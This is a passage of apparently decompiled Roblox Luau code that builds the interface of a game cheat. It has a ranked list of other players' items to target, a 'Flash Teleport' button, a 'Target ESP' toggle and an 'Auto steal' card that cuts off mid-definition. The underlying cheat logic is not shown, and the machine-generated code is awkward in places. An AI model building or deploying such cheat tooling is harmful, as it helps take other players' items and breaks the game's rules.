			local position = ui.smoothMoves[entry.Box] or entry.Box.Position
			saved[entry.Title] = {math.round(position.X.Offset), math.round(position.Y.Offset), math.round(entry.Width or 300)}
		else
			saved[entry.Title] = nil
		end
		ui.config.Floating = saved
		ui.saveConfig()
	end
	list5.Floating = function(arg45)
		if (type(arg45) == "table") and (next(arg45) == nil) then
			local v129 = ui.cards
			local cards2 = v129.Cards
			for key34, item34 in cards2 do
				key34 = ui.cards
				key34.Home(item34)
			end
		end
	end
	ui.connect(ui.UserInputService.InputChanged, function(input3)
		local pos = ui.cards
		local drag = pos.Drag
		if not (drag) then
			return
		end
		if input3.UserInputType ~= Enum.UserInputType.MouseMovement then
			if input3 ~= drag.Input then
				return
			end
		end
		pos = input3.Position - drag.From
		if not (drag.Moved) then
			if pos.Magnitude < 6 then
				return
			end
		end
		drag.Moved = true
		if not (drag.Entry.Floating) then
			input3 = ui.cards
			input3.Float(drag.Entry, drag.Start.X, drag.Start.Y)
		end
		input3 = ui.smoothMoves
		input3[drag.Entry.Box] = UDim2.fromOffset(drag.Start.X + pos.X, drag.Start.Y + pos.Y)
	end)
	ui.connect(ui.UserInputService.InputEnded, function(absolutePosition)
		local v130 = ui.cards
		local drag2 = v130.Drag
		if drag2 then
			if absolutePosition ~= drag2.Input then
				if absolutePosition.UserInputType ~= Enum.UserInputType.MouseButton1 then
					return
				end
			end
		else
			return
		end
		v130 = ui.cards
		v130.Drag = nil
		if not (drag2.Moved) then
			return
		end
		local position2, v131 = absolutePosition.Position, ui.window
		absolutePosition, v130 = v131.AbsolutePosition, ui.window
		local absoluteSize, v132 = v130.AbsoluteSize, ui.windowGroup
		if v132.Visible then
			if position2.X >= absolutePosition.X then
				if position2.X <= (absolutePosition.X + absoluteSize.X) then
					if position2.Y >= absolutePosition.Y then
						if position2.Y <= (absolutePosition.Y + absoluteSize.Y) then
							v131 = ui.cards
							v131.Home(drag2.Entry, true)
						end
					end
				end
			end
		end
		v131 = ui.cards
		v131.Remember(drag2.Entry)
	end)
	local v133 = 0
	local function v134(arg46, arg47, tbl25)
		local list26 = {}
		v133 += 1
		local v135 = ui.create
		local v136, v137 = v135("Frame", {Size = UDim2.new(1, 0, 0, 0), AutomaticSize = Enum.AutomaticSize.Y, BorderSizePixel = 0, LayoutOrder = v133}, arg46), ui.bindTheme
		v137(v136, "BackgroundColor3", "Card")
		v78(v136)
		v135 = ui.addCorner
		v135(v136, 12)
		v135 = ui.addFieldStroke
		v135(v136)
		v137 = ui.create
		v137("UIPadding", {PaddingTop = UDim.new(0, 12), PaddingBottom = UDim.new(0, 12), PaddingLeft = UDim.new(0, 14), PaddingRight = UDim.new(0, 14)}, v136)
		v135 = ui.create
		v135("UIListLayout", {Padding = UDim.new(0, 6), SortOrder = Enum.SortOrder.LayoutOrder}, v136)
		v135 = ui.create
		local v138, v139 = v135("Frame", {Size = UDim2.new(1, 0, 0, 20), BackgroundTransparency = 1, LayoutOrder = 0, Active = true}, v136), ui.icons
		v139.Draw(v138, tbl25, 16, "Accent").Root.Position = UDim2.fromOffset(0, 3)
		v137, tbl25, v139 = ui.addRowLabel, {Text = arg47}, ui.fonts
		tbl25.FontFace = v139.Bold
		tbl25.TextSize = 13
		tbl25.Size = UDim2.new(1, -48, 1, 0)
		tbl25.Position = UDim2.fromOffset(24, 0)
		v137(v138, tbl25)
		tbl25 = ui.create
		v137, v139 = tbl25("TextButton", {
			Size = UDim2.fromOffset(20, 20),
			Position = UDim2.new(1, -20, 0, 0),
			BackgroundTransparency = 1,
			AutoButtonColor = false,
			Text = "",
			Visible = false,
		}, v138), ui.icons
		v139.Draw(v137, "corner-up-left", 14, "Faint").Root.Position = UDim2.fromOffset(3, 4)
		local tbl26, v140 = {
			Box = v136,
			Home = arg46,
			Title = arg47,
			Pin = v137,
			Floating = false,
			Scale = nil,
		}, ui.cards
		list26[58] = tbl26
		v140.Hook(list26[58], v138)
		arg46 = ui.connect
		arg46(v137.MouseButton1Click, function()
			ui.cards.Home(list26[58], true)
			ui.cards.Remember(list26[58])
		end)
		return v136
	end
	local v141 = 0
	ui.slot59 = v141
	local v142 = function(card, height)
		ui.slot59 += 1
		return ui.create("Frame", {Size = UDim2.new(1, 0, 0, height), BackgroundTransparency = 1, BorderSizePixel = 0, LayoutOrder = ui.slot59}, card)
	end
	ui.addRow = v142
	local floating, v143 = function(card, label, key)
		local row = ui.addRow(card, 30)
		ui.addRowLabel(row, {Text = label, Size = UDim2.new(1, -56, 1, 0)})
		local track = ui.create("TextButton", {
			Size = UDim2.fromOffset(40, 22),
			Position = UDim2.new(1, -40, 0.5, -11),
			AutoButtonColor = false,
			Text = "",
			BorderSizePixel = 0,
		}, row)
		ui.addCorner(track, 11)
		local gradient = ui.addStroke(track, 0)
		local knob = ui.create("Frame", {Size = UDim2.fromOffset(16, 16), BorderSizePixel = 0}, track)
		ui.addCorner(knob, 8)
		local function paint(instant)
			local on = ui.config[key] == true
			gradient.Enabled = on
			local look = {BackgroundColor3 = if on then Color3.new(1, 1, 1) else ui.theme.FieldHover}
			local move = {
				Position = if on then UDim2.fromOffset(21, 3) else UDim2.fromOffset(3, 3),
				BackgroundColor3 = if on then ui.themer.Ink() else ui.theme.Sub,
			}
			ui.tween(track, look, if instant == true then 0.01 else 0.18)
			ui.tween(knob, move, if instant == true then 0.01 else 0.18)
		end
		paint(true)
		ui.onConfig(key, function()
			paint(false)
		end)
		table.insert(ui.themer.Hooks, paint)
		ui.connect(track.MouseButton1Click, function()
			ui.setConfig(key, not ui.config[key])
		end)
		return track
	end
	ui.makeControl = v143
	v18 = function(card, label, key, min, max, step, suffix)
		local row = ui.addRow(card, 42)
		ui.addRowLabel(row, {Text = label, Size = UDim2.new(1, -90, 0, 20)})
		local value = ui.addRowLabel(row, {
			Size = UDim2.fromOffset(84, 20),
			Position = UDim2.new(1, -84, 0, 0),
			FontFace = ui.fonts.Bold,
			TextXAlignment = Enum.TextXAlignment.Right,
		}, "Accent")
		local hit = ui.create("TextButton", {
			Size = UDim2.new(1, 0, 0, 20),
			Position = UDim2.fromOffset(0, 20),
			BackgroundTransparency = 1,
			AutoButtonColor = false,
			Text = "",
		}, row)
		local track = ui.create("Frame", {Size = UDim2.new(1, 0, 0, 6), Position = UDim2.new(0, 0, 0.5, -3), BorderSizePixel = 0}, hit)
		ui.bindTheme(track, "BackgroundColor3", "FieldHover")
		ui.addCorner(track, 3)
		local fill = ui.create("Frame", {Size = UDim2.fromScale(0, 1), BackgroundColor3 = Color3.new(1, 1, 1), BorderSizePixel = 0}, track)
		ui.addCorner(fill, 3)
		ui.addStroke(fill, 0)
		local knob = ui.create("Frame", {
			Size = UDim2.fromOffset(14, 14),
			AnchorPoint = Vector2.new(0.5, 0.5),
			Position = UDim2.fromScale(0, 0.5),
			BackgroundColor3 = Color3.new(1, 1, 1),
			BorderSizePixel = 0,
			ZIndex = 2,
		}, track)
		ui.addCorner(knob, 7)
		local function paint()
			local current = math.clamp(tonumber(ui.config[key]) or min, min, max)
			local ratio = (current - min) / (max - min)
			local text = if step < 1 then string.format("%.2f", current) else string.format("%d", math.round(current))
			value.Text = if suffix == "$" then "$" .. text else text .. suffix
			ui.tween(fill, {Size = UDim2.fromScale(ratio, 1)}, 0.1)
			ui.tween(knob, {Position = UDim2.fromScale(ratio, 0.5)}, 0.1)
		end
		paint()
		ui.onConfig(key, paint)
		local function set(x)
			local ratio = math.clamp((x - track.AbsolutePosition.X) / math.max(track.AbsoluteSize.X, 1), 0, 1)
			local new = math.clamp(math.round((min + (max - min) * ratio) / step) * step, min, max)
			new = math.round(new * 100) / 100
			if new ~= ui.config[key] then
				ui.setConfig(key, new, true)
			end
		end
		ui.connect(hit.InputBegan, function(input)
			if ui.makeDraggable(input) then
				ui.makeControl = {Input = input, Set = set}
				set(input.Position.X)
			end
		end)
		return row
	end
	ui.connect(ui.UserInputService.InputChanged, function(input4)
		if not ui.makeControl then
			return
		end
		if (input4.UserInputType == Enum.UserInputType.MouseMovement) or (input4 == ui.makeControl.Input) then
			ui.makeControl.Set(input4.Position.X)
		end
	end)
	ui.connect(ui.UserInputService.InputEnded, function(input5)
		if ui.makeControl then
			if input5 == ui.makeControl.Input then
				ui.makeControl = nil
				local v144 = ui.saveConfig
				v144()
			elseif input5.UserInputType == Enum.UserInputType.MouseButton1 then
				ui.makeControl = nil
				local v145 = ui.saveConfig
				v145()
			end
		end
	end)
	playerGui = function(card, label, key)
		local row = ui.addRow(card, 30)
		ui.addRowLabel(row, {Text = label, Size = UDim2.new(1, -120, 1, 0)})
		local button = ui.create("TextButton", {
			Size = UDim2.fromOffset(104, 26),
			Position = UDim2.new(1, -104, 0.5, -13),
			AutoButtonColor = false,
			FontFace = ui.fonts.Semi,
			TextSize = 12,
			TextTruncate = Enum.TextTruncate.AtEnd,
			Text = "",
			BorderSizePixel = 0,
		}, row)
		ui.bindTheme(button, "BackgroundColor3", "Field")
		ui.bindTheme(button, "TextColor3", "Text")
		ui.addCorner(button, 8)
		ui.addFieldStroke(button)
		local function paint()
			local name = ui.config[key]
			button.Text = if ui.state.Binding == key then "Press a key" elseif name == "" then "None" else name
		end
		paint()
		ui.onConfig(key, paint)
		ui.nav.KeyPainters = ui.nav.KeyPainters or {}
		table.insert(ui.nav.KeyPainters, paint)
		ui.connect(button.MouseButton1Click, function()
			ui.state.Binding = if ui.state.Binding == key then nil else key
			for _, painter in ui.nav.KeyPainters do
				painter()
			end
		end)
		return button
	end
	local function v146(draw3, label3, arg48, arg49, arg50)
		local list27 = {}
		list27[69] = arg49
		local tbl27 = ui.addRow
		local color, v147 = tbl27(draw3, 34), ui.create
		local v148, v149 = v147("TextButton", {Size = UDim2.fromScale(1, 1), AutoButtonColor = false, Text = "", BorderSizePixel = 0}, color), ui.addCorner
		list27[68] = v148
		v149(list27[68], 9)
		tbl27 = if arg50 == "Bad" then "Bad" else "Field"
		if arg50 == "Primary" then
			list27[68].BackgroundColor3 = Color3.new(1, 1, 1)
			draw3 = ui.addStroke
			draw3(list27[68], 0)
		else
			v147 = ui.bindTheme
			v147(list27[68], "BackgroundColor3", tbl27)
		end
		color, v149 = if (arg50 == "Primary") or (arg50 == "Bad") then Color3.new(1, 1, 1) else "Text", ui.icons
		draw3 = v149.Draw(list27[68], arg48, 16, color)
		draw3.Root.Position = UDim2.fromOffset(12, 10)
		v149, tbl27, arg48 = ui.create, {BackgroundTransparency = 1, Size = UDim2.new(1, -44, 1, 0), Position = UDim2.fromOffset(36, 0)}, ui.fonts
		tbl27.FontFace = arg48.Bold
		tbl27.TextSize = 13
		tbl27.Text = label3
		tbl27.TextXAlignment = Enum.TextXAlignment.Left
		label3 = v149("TextLabel", tbl27, list27[68])
		if type(color) == "string" then
			arg48 = ui.bindTheme
			arg48(label3, "TextColor3", "Text")
		else
			label3.TextColor3 = color
		end
		if arg50 == "Primary" then
			table.insert(ui.themer.Inks, draw3)
			table.insert(ui.themer.Inks, label3)
		end
		v147 = ui.connect
		v147(list27[68].MouseEnter, function()
			ui.tween(list27[68], {BackgroundTransparency = 0.15}, 0.15)
		end)
		v147 = ui.connect
		v147(list27[68].MouseLeave, function()
			ui.tween(list27[68], {BackgroundTransparency = 0}, 0.15)
		end)
		v147 = ui.connect
		v147(list27[68].MouseButton1Click, function()
			list27[69]()
		end)
		return list27[68]
	end
	local function v150(arg51, arg52, arg53, arg54)
		local list28 = {}
		list28[75] = arg54
		local base = ui.create
		local v151, v152, v153 = ui.window, base("TextButton", {Size = UDim2.fromScale(1, 1), BackgroundTransparency = 1, Text = "", ZIndex = 50}, ui.window), ui.nav
		list28[70] = v152
		base = v153.Base
		local v154, list29, minVal, v155 = ui.window, (arg51.AbsolutePosition - ui.window.AbsolutePosition) / base, math.min((#arg52 * 28) + 8, 220), ui.create
		local tbl28, v156 = {
			Size = UDim2.fromOffset(math.max(arg51.AbsoluteSize.X / base, 170), minVal),
			Position = UDim2.fromOffset(list29.X, (list29.Y + (arg51.AbsoluteSize.Y / base)) + 4),
			BorderSizePixel = 0,
			ZIndex = 51,
			ScrollBarThickness = 3,
			CanvasSize = UDim2.fromOffset(0, (#arg52 * 28) + 8),
		}, ui.theme
		tbl28.BackgroundColor3 = v156.Card
		arg51 = ui.window
		local v157, label4 = v155("ScrollingFrame", tbl28, arg51), ui.addCorner
		list28[71] = v157
		label4(list28[71], 10)
		base, list29, v156 = ui.create, {}, ui.theme
		list29.Color = v156.Line
		base("UIStroke", list29, list28[71])
		label4 = ui.create
		label4("UIPadding", {PaddingTop = UDim.new(0, 4), PaddingLeft = UDim.new(0, 4), PaddingRight = UDim.new(0, 4)}, list28[71])
		tbl28 = ui.create
		tbl28("UIListLayout", {SortOrder = Enum.SortOrder.LayoutOrder}, list28[71])
		local v158, v159 = function()
			list28[70]:Destroy()
			list28[71]:Destroy()
		end, ui.connect
		list28[74] = v158
		v159(list28[70].MouseButton1Click, list28[74])
		for key35, item35 in arg52 do
			local list30 = {}
			list30[76] = item35
			local v160, v161 = list30[76].Value == arg53, ui.create
			list30[72] = v160
			tbl28, arg51 = {Size = UDim2.new(1, 0, 0, 28), AutoButtonColor = false}, ui.theme
			tbl28.BackgroundColor3 = arg51.FieldHover
			v155 = if list30[72] then 0 else 1
			tbl28.BackgroundTransparency = v155
			tbl28.Text = "  " .. list30[76].Text
			list29 = nil
			if list30[72] then
				v156 = ui.fonts
				list29 = v156.Bold
			else
				v153 = ui.fonts
				list29 = v153.Medium
			end
			tbl28.FontFace = list29
			tbl28.TextSize = 12
			base = nil
			if list30[72] then
				minVal = ui.theme
				base = minVal.Accent
			else
				label4 = ui.theme
				base = label4.Text
			end
			tbl28.TextColor3 = base
			tbl28.TextXAlignment = Enum.TextXAlignment.Left
			tbl28.TextTruncate = Enum.TextTruncate.AtEnd
			tbl28.ZIndex = 52
			tbl28.LayoutOrder = key35
			local v162, v163 = v161("TextButton", tbl28, list28[71]), ui.addCorner
			list30[73] = v162
			v163(list30[73], 7)
			v163 = ui.connect
			v163(list30[73].MouseEnter, function()
				if not list30[72] then
					list30[73].BackgroundTransparency = 0
				end
			end)
			v159 = ui.connect
			v159(list30[73].MouseLeave, function()
				if not list30[72] then
					list30[73].BackgroundTransparency = 1
				end
			end)
			v163 = ui.connect
			v163(list30[73].MouseButton1Click, function()
				list28[74]()
				list28[75](list30[76].Value)
			end)
		end
	end
	draw = v122("Targets", "crosshair", 1)
	ui.renderRows = function()
	end
	local tbl29 = ui.create("Frame", {Size = UDim2.new(1, 0, 0, 34), BorderSizePixel = 0}, draw)
	ui.bindTheme(tbl29, "BackgroundColor3", "Field")
	ui.addCorner(tbl29, 9)
	local v164 = ui.addFieldStroke(tbl29)
	ui.searchStroke = v164
	ui.icons.Draw(tbl29, "search", 15, "Faint").Root.Position = UDim2.fromOffset(11, 11)
	local v165 = ui.create("TextBox", {
		Size = UDim2.new(1, -44, 1, 0),
		Position = UDim2.fromOffset(34, 0),
		BackgroundTransparency = 1,
		ClearTextOnFocus = false,
		PlaceholderText = "Search",
		Text = "",
		FontFace = ui.fonts.Medium,
		TextSize = 13,
		TextXAlignment = Enum.TextXAlignment.Left,
	}, tbl29)
	ui.searchBox = v165
	ui.bindTheme(ui.searchBox, "TextColor3", "Text")
	ui.bindTheme(ui.searchBox, "PlaceholderColor3", "Faint")
	ui.connect(ui.searchBox.Focused, function()
		ui.searchStroke.Color = ui.theme.Accent
	end)
	ui.connect(ui.searchBox.FocusLost, function()
		ui.searchStroke.Color = ui.theme.Line
	end)
	ui.connect(ui.searchBox:GetPropertyChangedSignal("Text"), function()
		ui.filters.Search = string.lower(ui.searchBox.Text)
		ui.renderRows()
	end)
	local v166 = ui.create("Frame", {Size = UDim2.new(1, 0, 0, 28), Position = UDim2.fromOffset(0, 42), BackgroundTransparency = 1}, draw)
	ui.filterBar = v166
	ui.create("UIListLayout", {FillDirection = Enum.FillDirection.Horizontal, Padding = UDim.new(0, 6), SortOrder = Enum.SortOrder.LayoutOrder}, ui.filterBar)
	local v167, v168, v169, v170, v171 = function(icon, order, onClick)
		local button = ui.create("TextButton", {
			Size = UDim2.fromOffset(0, 28),
			AutomaticSize = Enum.AutomaticSize.X,
			AutoButtonColor = false,
			Text = "",
			BorderSizePixel = 0,
			LayoutOrder = order,
			BackgroundColor3 = ui.theme.Field,
		}, ui.filterBar)
		ui.addCorner(button, 8)
		local glyph = ui.icons.Draw(button, icon, 13, ui.theme.Faint)
		glyph.Root.Position = UDim2.fromOffset(9, 8)
		local text = ui.create("TextLabel", {
			BackgroundTransparency = 1,
			AutomaticSize = Enum.AutomaticSize.X,
			Size = UDim2.new(0, 0, 1, 0),
			Position = UDim2.fromOffset(27, 0),
			FontFace = ui.fonts.Semi,
			TextSize = 12,
			TextColor3 = ui.theme.Sub,
			Text = "",
		}, button)
		ui.create("UIPadding", {PaddingRight = UDim.new(0, 10)}, text)
		ui.connect(button.MouseButton1Click, function()
			onClick(button)
		end)
		return {Button = button, Glyph = glyph, Text = text}
	end
	ui.ownerChip = v168
	ui.mutationChip = v169
	ui.sortChip = v170
	ui.trashChip = v171
	local v172 = function()
		local function paint(chip, text, active)
			if not chip then
				return
			end
			chip.Text.Text = text
			chip.Text.TextColor3 = if active then ui.theme.Text else ui.theme.Sub
			chip.Button.BackgroundColor3 = if active then ui.theme.FieldHover else ui.theme.Field
			ui.icons.Paint(chip.Glyph, if active then ui.theme.Accent else ui.theme.Faint)
		end
		local filters, config = ui.filters, ui.config
		paint(ui.ownerChip, if filters.Owner ~= "" then filters.Owner else "Base", filters.Owner ~= "")
		paint(ui.mutationChip, if filters.Mutation ~= "" then filters.Mutation else "Mutation", filters.Mutation ~= "")
		paint(ui.sortChip, if config.SortByValue then "Value" else "Income", config.SortByValue == true)
		paint(ui.trashChip, if config.SkipTrash then "Trash hidden" else "Trash shown", config.SkipTrash == true)
	end
	ui.updateChips = v172
	ui.ownerChip = v167("house", 1, function(arg55)
		local list31, tbl30, target3 = {}, {{Text = "All", Value = ""}}, ui.state
		for key36, item36 in target3.Rows do
			if not (list31[item36.Owner]) then
				list31[item36.Owner] = true
				tbl30[#tbl30 + 1] = {Text = item36.Owner, Value = item36.Owner}
			end
		end
		target3 = ui.filters
		v150(arg55, tbl30, target3.Owner, function(value)
			ui.filters.Owner = value
			ui.updateChips()
			ui.renderRows()
		end)
	end)
	ui.mutationChip = v167("gem", 2, function(arg56)
		local list32, tbl31, v173 = {}, {{Text = "All", Value = ""}}, ui.state
		for key37, item37 in v173.Rows do
			key37 = item37.Mutation or "None"
			if not (list32[key37]) then
				list32[key37] = true
				tbl31[#tbl31 + 1] = {Text = key37, Value = key37}
			end
		end
		v173 = ui.filters
		v150(arg56, tbl31, v173.Mutation, function(value)
			ui.filters.Mutation = value
			ui.updateChips()
			ui.renderRows()
		end)
	end)
	ui.sortChip = v167("trending-up", 3, function()
		ui.setConfig("SortByValue", not ui.config.SortByValue)
	end)
	ui.trashChip = v167("trash-2", 4, function()
		ui.setConfig("SkipTrash", not ui.config.SkipTrash)
	end)
	ui.updateChips()
	table.insert(ui.themer.Hooks, ui.updateChips)
	tbl29 = {"SortByValue", "SkipTrash", "TrashPrice", "TrashIncome"}
	for key38, item38 in tbl29 do
		ui.onConfig(item38, function()
			ui.state.ResetRank()
			ui.updateChips()
			ui.renderRows()
		end)
	end
	local v174 = ui.create("ScrollingFrame", {
		Size = UDim2.new(1, 0, 1, -140),
		Position = UDim2.fromOffset(0, 78),
		BackgroundTransparency = 1,
		BorderSizePixel = 0,
		ScrollBarThickness = 3,
		CanvasSize = UDim2.new(),
		AutomaticCanvasSize = Enum.AutomaticSize.Y,
	}, draw)
	ui.rowsFrame = v174
	ui.bindTheme(ui.rowsFrame, "ScrollBarImageColor3", "Accent")
	ui.create("UIListLayout", {Padding = UDim.new(0, 6), SortOrder = Enum.SortOrder.LayoutOrder}, ui.rowsFrame)
	ui.create("UIPadding", {PaddingRight = UDim.new(0, 8), PaddingTop = UDim.new(0, 2), PaddingLeft = UDim.new(0, 2), PaddingBottom = UDim.new(0, 2)}, ui.rowsFrame)
	local v175 = ui.create("Frame", {Size = UDim2.new(1, 0, 1, -140), Position = UDim2.fromOffset(0, 78), BackgroundTransparency = 1, Visible = false}, draw)
	ui.icons.Draw(v175, "search", 28, "Faint").Root.Position = UDim2.new(0.5, -14, 0.5, -14)
	v167 = ui.create("Frame", {Size = UDim2.new(1, 0, 0, 50), Position = UDim2.new(0, 0, 1, -54), BackgroundTransparency = 1}, draw)
	local v176 = ui.create("TextButton", {
		Size = UDim2.new(1, -56, 1, 0),
		AutoButtonColor = false,
		Text = "",
		BorderSizePixel = 0,
		BackgroundColor3 = Color3.new(1, 1, 1),
	}, v167)
	ui.refreshButton = v176
	ui.addCorner(ui.refreshButton, 12)
	local v177 = ui.addStroke(ui.refreshButton, 0)
	draw = ui.icons.Draw(ui.refreshButton, "zap", 20, Color3.new(1, 1, 1))
	draw.Root.Position = UDim2.fromOffset(16, 15)
	local label5 = ui.create("TextLabel", {
		BackgroundTransparency = 1,
		Size = UDim2.new(1, -60, 0, 18),
		Position = UDim2.fromOffset(46, 8),
		FontFace = ui.fonts.Bold,
		TextSize = 15,
		TextColor3 = Color3.new(1, 1, 1),
		Text = "FLASH",
		TextXAlignment = Enum.TextXAlignment.Left,
	}, ui.refreshButton)
	local label6 = ui.create("TextLabel", {
		BackgroundTransparency = 1,
		Size = UDim2.new(1, -60, 0, 14),
		Position = UDim2.fromOffset(46, 27),
		FontFace = ui.fonts.Medium,
		TextSize = 11,
		TextColor3 = Color3.new(1, 1, 1),
		TextTransparency = 0.2,
		Text = "",
		TextXAlignment = Enum.TextXAlignment.Left,
		TextTruncate = Enum.TextTruncate.AtEnd,
	}, ui.refreshButton)
	table.insert(ui.themer.Inks, draw)
	table.insert(ui.themer.Inks, label5)
	table.insert(ui.themer.Inks, label6)
	ui.connect(ui.refreshButton.MouseEnter, function()
		ui.tween(ui.refreshButton, {BackgroundTransparency = 0.12}, 0.15)
	end)
	ui.connect(ui.refreshButton.MouseLeave, function()
		ui.tween(ui.refreshButton, {BackgroundTransparency = 0}, 0.15)
	end)
	ui.connect(ui.refreshButton.MouseButton1Click, function()
		ui.rescan()
	end)
	tbl29 = ui.create("TextButton", {
		Size = UDim2.fromOffset(50, 50),
		Position = UDim2.new(1, -50, 0, 0),
		AutoButtonColor = false,
		Text = "",
		BorderSizePixel = 0,
	}, v167)
	ui.bindTheme(tbl29, "BackgroundColor3", "Field")
	ui.addCorner(tbl29, 12)
	ui.addFieldStroke(tbl29)
	ui.icons.Draw(tbl29, "refresh-cw", 18, "Sub").Root.Position = UDim2.fromOffset(16, 16)
	ui.connect(tbl29.MouseButton1Click, function()
		ui.filters.Search, ui.filters.Owner, ui.filters.Mutation = "", "", ""
		if not ui.state.Busy then
			ui.state.Picked = nil
		end
		ui.searchBox.Text = ""
		ui.state.ResetRank()
		ui.updateChips()
		ui.renderRows()
	end)
	local function v178()
		local v179 = ui.state
		local picked3, inst8 = v179.Picked
		if picked3 then
			inst8 = picked3
		else
			v179 = ui.state
			inst8 = v179.Visible[1]
		end
		v179 = ui.state
		if v179.Busy then
			label5.Text = "FLASHING…"
			local status, lastResult = (S.AutoGrab.State.Status ~= "") and S.AutoGrab.State.Status
			if status then
				lastResult = status
			else
				picked3 = ui.state
				lastResult = picked3.LastResult
			end
			label6.Text = lastResult
		else
			label5.Text = "FLASH"
			label6.Text = if inst8 then inst8.Name else ""
		end
	end
	local v180 = function(item)
		local filters = ui.filters
		if filters.Search ~= "" and not string.find(string.lower(item.Name), filters.Search, 1, true) then
			return false
		elseif filters.Owner ~= "" and item.Owner ~= filters.Owner then
			return false
		end
		return filters.Mutation == "" or (item.Mutation or "None") == filters.Mutation
	end
	local v181 = function(index)
		local button = ui.create("TextButton", {
			Size = UDim2.new(1, 0, 0, 50),
			AutoButtonColor = false,
			Text = "",
			BorderSizePixel = 0,
			BackgroundColor3 = ui.theme.Field,
			LayoutOrder = index,
		}, ui.rowsFrame)
		ui.addCorner(button, 10)
		local pick = ui.create("UIStroke", {Thickness = 1.5, Color = Color3.new(1, 1, 1), Transparency = 1, ApplyStrokeMode = Enum.ApplyStrokeMode.Border}, button)
		ui.addStroke(pick, 0)
		local rank = ui.create("Frame", {Size = UDim2.fromOffset(28, 28), Position = UDim2.new(0, 10, 0.5, -14), BorderSizePixel = 0}, button)
		ui.addCorner(rank, 8)
		local rankGrad = ui.addStroke(rank, 45)
		local function label(properties, font, size)
			properties.BackgroundTransparency = 1
			properties.FontFace = font
			properties.TextSize = size
			properties.Text = ""
			properties.TextTruncate = Enum.TextTruncate.AtEnd
			return ui.create("TextLabel", properties, button)
		end
		local row = {
			Item = button,
			Pick = pick,
			Rank = rank,
			RankGrad = rankGrad,
			RankText = ui.create("TextLabel", {Size = UDim2.fromScale(1, 1), BackgroundTransparency = 1, FontFace = ui.fonts.Bold, TextSize = 12, Text = ""}, rank),
			Title = label({Size = UDim2.new(1, -160, 0, 18), Position = UDim2.fromOffset(48, 7), TextXAlignment = Enum.TextXAlignment.Left}, ui.fonts.Bold, 14),
			Meta = label({Size = UDim2.new(1, -160, 0, 14), Position = UDim2.fromOffset(48, 27), TextXAlignment = Enum.TextXAlignment.Left}, ui.fonts.Medium, 11),
			Worth = label({Size = UDim2.fromOffset(100, 18), Position = UDim2.new(1, -110, 0, 7), TextXAlignment = Enum.TextXAlignment.Right}, ui.fonts.Bold, 14),
			Extra = label({Size = UDim2.fromOffset(100, 14), Position = UDim2.new(1, -110, 0, 27), TextXAlignment = Enum.TextXAlignment.Right}, ui.fonts.Medium, 11),
			Hover = false,
			Entry = nil,
		}
		ui.nav.Rows[index] = row
		ui.connect(button.MouseEnter, function()
			row.Hover = true
			ui.tween(button, {BackgroundColor3 = ui.theme.FieldHover}, 0.15)
		end)
		ui.connect(button.MouseLeave, function()
			row.Hover = false
			ui.tween(button, {BackgroundColor3 = ui.theme.Field}, 0.15)
		end)
		ui.connect(button.MouseButton1Click, function()
			if ui.state.Busy or not row.Entry then
				return
			end
			ui.state.Picked = if ui.formatIncome(row.Entry, ui.state.Picked) then nil else row.Entry
			ui.renderRows()
		end)
		return row
	end
	ui.renderRows = function()
		local v182, list33 = v34(), ui.state
		list33.Rows = v182
		list33 = {}
		for key39, item39 in v182 do
			if v180(item39) then
				list33[#list33 + 1] = item39
			end
		end
		local v183 = ui.state
		v183.Visible = list33
		v183 = ui.state
		local picked4, v184 = v183.Picked, false
		for key40, item40 in v182 do
			key40 = ui.formatIncome
			v184 = if key40(item40, picked4) then true else v184
		end
		v175.Visible = #list33 == 0
		for key41, item41 in list33 do
			v183 = ui.nav
			local v185 = v183.Rows[key41] or v181(key41)
			v185.Entry = item41
			local item42 = v185.Item
			item42.Visible = true
			item42.LayoutOrder = key41
			if not (v185.Hover) then
				local v186 = ui.theme
				item42.BackgroundColor3 = v186.Field
			end
			item42 = key41 <= 3
			v185.RankText.Text = tostring(key41)
			local rankText, sub = v185.RankText
			if item42 then
				local v187 = ui.themer
				sub = v187.Ink()
			else
				local v188 = ui.theme
				sub = v188.Sub
			end
			rankText.TextColor3 = sub
			local rank, color2 = v185.Rank
			if item42 then
				color2 = Color3.new(1, 1, 1)
			else
				rankText = ui.theme
				color2 = rankText.FieldHover
			end
			rank.BackgroundColor3 = color2
			rankText, rank = v185.Rank, if key41 == 1 then 0 else if item42 then 0.3 else 0
			rankText.BackgroundTransparency = rank
			v185.RankGrad.Enabled = item42
			key41, rank = v21(item41)
			v185.Title.Text = item41.Name
			rankText = nil
			rankText, v185.Title.TextColor3 = ui.theme, ui.theme.Text
			local meta, format, owner, floor, worth = v185.Meta, string.format, item41.Owner, item41.Floor, if item41.Mutation then "  ·  " .. item41.Mutation else ""
			meta.Text = format("%s  ·  F%d%s", owner, floor, worth)
			color2 = nil
			color2, v185.Meta.TextColor3 = ui.theme, ui.theme.Faint
			item42 = ui.config
			if item42.SortByValue and key41 then
				worth, floor, owner = v185.Worth, string.format, if rank then "~" else ""
				worth.Text = floor("%s$%.2f", owner, key41)
				v185.Extra.Text = v11(item41.Income)
			else
				v185.Worth.Text = v11(item41.Income)
				color2, format = v185.Extra, if key41 then string.format("$%.2f", key41) else ""
				color2.Text = format
			end
			floor = nil
			floor, v185.Worth.TextColor3 = ui.theme, ui.theme.Good
			owner = nil
			owner, v185.Extra.TextColor3 = ui.theme, ui.theme.Faint
			owner = ui.formatIncome
			floor, item42 = owner(item41, picked4), v185.Pick.Transparency
			owner = if floor then 0 else 1
			if item42 ~= owner then
				format, key41, rank, rankText = ui.tween, v185.Pick, {}, if floor then 0 else 1
				rank.Transparency = rankText
				format(key41, rank, 0.2)
			end
		end
		local v189, v190 = #list33 + 1, ui.nav
		v183 = #v190.Rows
		for i6 = v189, v183, 1 do
			v190 = ui.nav
			v190.Rows[i6].Item.Visible = false
			list33 = ui.nav
			list33.Rows[i6].Entry = nil
		end
		if picked4 then
			if not (v184) then
				if #v182 > 0 then
					if not (v38()) then
						list33 = ui.state
						if not (list33.Busy) then
							v183 = ui.state
							v183.Picked = nil
						end
					end
				end
			end
		end
		v178()
	end
	table.insert(ui.themer.Hooks, function()
		ui.renderRows()
	end)
	draw = wait((v122("Flash", "zap", 2)))
	v167 = v134(draw, "Flash Teleport", "zap")
	v146(v167, "Flash now", "zap", ui.rescan, "Primary")
	playerGui(v167, "Flash key", "FlashKey")
	floating(v167, "Target ESP", "TargetESP")
	v167 = v134(draw, "Auto steal", "target")
	do
		draw = ui.addRow(v167, 30)
		ui.addRowLabel(draw, {Text = "Mode", Size = UDim2.new(1, -170, 1, 0)})
